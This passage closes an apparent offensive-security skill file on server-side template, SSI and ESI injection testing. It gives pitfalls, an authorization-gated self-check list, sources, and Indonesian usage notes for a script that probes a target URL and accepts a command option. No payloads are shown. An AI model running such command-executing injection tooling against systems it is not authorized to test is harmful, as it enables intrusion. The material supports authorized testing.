- Forgetting second rendering passes: values rendered once as data can be re-rendered as templates by export, email, or error-handling paths.
- Losing determinism: chains that depend on subclass indexes shift between versions and deployments; record the exact environment where the chain was proven and note fragility honestly.
- Over-extracting through a blind oracle — pulling bulk data character by character when identifying the engine and one identifier would prove the class.

## Self-check

- [ ] Authorization & scope gate completed, including an agreed proof ceiling, before the first probe.
- [ ] Candidate injection points inventoried across immediate, stored, email, PDF, and error-page rendering contexts.
- [ ] Detection used a polyglot plus per-family arithmetic probes, not a single delimiter guess.
- [ ] Server-side evaluation verified in the raw response, excluding client-side rendering as the source.
- [ ] Engine fingerprinted with at least two independent discriminators (for example, string-multiplication semantics plus an engine-specific feature or error).
- [ ] Host language, framework, and sandbox status identified or explicitly recorded as unknown.
- [ ] Proof chain kept at or below the agreed ceiling: benign identifier or `id`/`whoami`-class command only; no shells, writes, or persistence.
- [ ] Any unexpected secret exposure stopped at category-level recording and reported through the agreed channel.
- [ ] Blind results, where used, backed by calibrated oracle data with baselines and thresholds.
- [ ] Bypass and sandbox-escape attempts logged, including the ones that failed.
- [ ] Findings written in Evidence -> Finding -> Path format, with demonstrated impact separated from potential impact.
- [ ] Sibling inputs and rendering contexts checked for the same pattern, and retest steps defined for the fix.
- [ ] Every named technique in this file is real and sourceable; nothing is invented for length.

## Sources & references

- OWASP Cheat Sheet Series — Server Side Template Injection Prevention Cheat Sheet (CWE-1336; the three input-to-code crossings; engine configuration for Jinja2 `SandboxedEnvironment`, Twig sandbox `SecurityPolicy`, FreeMarker `ALLOWS_NOTHING_RESOLVER` and `?api` guidance).
- OWASP Web Security Testing Guide — WSTG-INJT-18, Testing for Server-Side Template Injection.
- PortSwigger Research — James Kettle, "Server-Side Template Injection" (foundational methodology); PortSwigger Web Security Academy SSTI labs, including "SSTI in an unknown language with a documented exploit" and "SSTI using documentation" (FreeMarker `Execute` via the engine's own Javadoc).
- CWE-1336 (Improper Neutralization of Special Elements Used in a Template Engine), CWE-917 (Improper Neutralization of Special Elements Used in an Expression Language — EL injection), CWE-94 (Code Injection).
- Atlassian Security Advisory 2019-07-10 — CVE-2019-11581, Jira Server/Data Center Velocity template injection (ContactAdministrators / SendBulkMail).
- Atlassian Confluence Security Advisory, August 2021 — CVE-2021-26084, OGNL injection in Velocity templates; contemporaneous exploitation reporting (Bad Packets honeypot observations, TechTarget, September 2021).
- Spring — CVE-2022-22947, Spring Cloud Gateway SpEL injection via actuator routes.
- NVD — CVE-2021-23369 (Handlebars, fixed 4.7.7) and CVE-2019-19919 (Handlebars prototype access).
- Engine documentation — Jinja2 Sandbox documentation; Twig Sandbox documentation; Apache FreeMarker FAQ on uploaded templates and the Configurable API; Apache Velocity developer documentation; Thymeleaf documentation on expression preprocessing and restricted expressions; Handlebars runtime options (`allowProtoPropertiesByDefault`, `allowProtoMethodsByDefault`).
- MITRE ATT&CK — T1190 Exploit Public-Facing Application; T1059 Command and Scripting Interpreter; T1083 File and Directory Discovery; T1005 Data from Local System.
- HackTricks and PayloadsAllTheThings SSTI pages — used as practitioner indexes for engine coverage cross-checking only; every technique retained here was verified against the primary sources above.
- OWASP Web Security Testing Guide — WSTG-INPV-08, Testing for SSI Injection (CWE-97; the directive character set and the `echo` / `exec` / `include` probe family).
- Apache HTTP Server documentation — `mod_include` (directive set, `Options Includes` / `IncludesNOEXEC`, `XBitHack`, the default processing-error message); nginx documentation — `ngx_http_ssi_module` (command set, `ssi on;`, and the absence of an `exec` command); Microsoft IIS documentation — Server-Side Includes directives and the `SSIExecDisable` setting.
- W3C — ESI Language Specification 1.0 (NOTE, 2001; tag set, `$(VAR)` / `$(VAR{key})` variable syntax, `Surrogate-Control` opt-in model).
- GoSecure — Louis Dion-Marcil, Laurent Desaulniers, Olivier Bilodeau, "Beyond XSS: Edge Side Include Injection" (Black Hat USA 2018 whitepaper; the per-processor capability survey behind the include/vars/cookie-access distinctions, the SSRF and `HttpOnly`-bypass shapes, and the XSLT-adjacent findings). ESI injection also appeared in PortSwigger's Top 10 Web Hacking Techniques of 2018.
- Vendor documentation — Akamai Edge Side Includes (full tag and variable support); Varnish ESI documentation (`beresp.do_esi`, supported tag subset, no variable substitution in Varnish Cache); Fastly ESI documentation (supported subset, `Surrogate-Control` opt-in).
- CWE-97 (Improper Neutralization of Server-Side Includes (SSI) Within a Web Page); CWE-918 (Server-Side Request Forgery) for the surrogate-fetch shape in ESI exploitation.

- Verified entry points: OWASP Server Side Template Injection Prevention Cheat Sheet
  https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Template_Injection_Prevention_Cheat_Sheet.html
  · PortSwigger Research, Server-Side Template Injection
  https://portswigger.net/research/server-side-template-injection · PortSwigger Web Security
  Academy, Server-side template injection
  https://portswigger.net/web-security/server-side-template-injection · CWE-1336: Improper
  Neutralization of Special Elements Used in a Template Engine
  https://cwe.mitre.org/data/definitions/1336.html · CWE-917: Improper Neutralization of Special
  Elements Used in an Expression Language Statement https://cwe.mitre.org/data/definitions/917.html
  · CWE-94: Improper Control of Generation of Code https://cwe.mitre.org/data/definitions/94.html ·
  Jinja, Sandbox https://jinja.palletsprojects.com/en/stable/sandbox/ · Twig Documentation
  https://twig.symfony.com/doc/3.x/ · Apache FreeMarker Manual https://freemarker.apache.org/docs/ ·
  Apache HTTP Server, mod_include https://httpd.apache.org/docs/current/mod/mod_include.html ·
  nginx, ngx_http_ssi_module https://nginx.org/en/docs/http/ngx_http_ssi_module.html

---
*Part of Muse-Red by adip (adiprmx) — the original library at github.com/adiprmx/Muse-Red. © 2026 adip, licensed under the Muse-Red License (MRL) v1.0.*

<!-- usage:start -->


## Paket skrip — cara pakai

offensive-ssti - template injection operator.

**Prasyarat:** Python 3.9+ dan repo ini sudah di-clone. Tidak ada dependensi
eksternal; semua modul memakai stdlib. Skrip berjalan sama di Android (Termux atau
Harness), Linux, macOS dan Windows — shell dan path dipilih otomatis lewat
`mred.sysinfo`.

Berkas alat: `scripts/offensive_ssti.py`

### Langkah 1 — cek alatnya ada

```bash
python3 tools/muse-run.py ssti --help
```

Sinopsis: `usage: offensive_ssti [-h] [--url URL] [--cmd CMD] [--timeout TIMEOUT] [--evidence EVIDENCE]`

### Langkah 2 — jalankan dari root repo

```bash
python3 tools/muse-run.py ssti --url 'https://target.tld'
```

Tambahkan `--evidence ./evidence` untuk menyimpan bukti JSONL/TSV berstempel
waktu. Semua temuan yang mau masuk laporan harus lewat folder ini.

```bash
python3 tools/muse-run.py ssti --evidence ./evidence
```

### Langkah 3 — baca hasilnya

- exit code `0` = alat selesai, bukan berarti target rentan
- exit code `1` = gagal jalan (argumen salah, target tidak merespons, atau nol temuan)
- output manusia ada di stdout, bukti mesin ada di `evidence/`

### Opsi

| Opsi | Arti |
|---|---|
| `--help` | show this help message and exit |
| `--url URL` | URL dengan FUZZ atau ?q=1 |
| `--cmd CMD` | — |
| `--timeout TIMEOUT` | — |
| `--evidence EVIDENCE` | — |

### Kalau gagal

| Gejala | Penyebab | Tindakan |
|---|---|---|
| `tidak ada script` | nama salah | `python3 tools/muse-run.py --list` |
| timeout | target lambat / filter | naikkan `--timeout`, pakai proxy |
| `ModuleNotFoundError: mred` | dijalankan bukan dari root | `cd` ke root repo |
| nol temuan | bisa jadi target aman | cek manual sebelum menyimpulkan |
<!-- usage:end -->
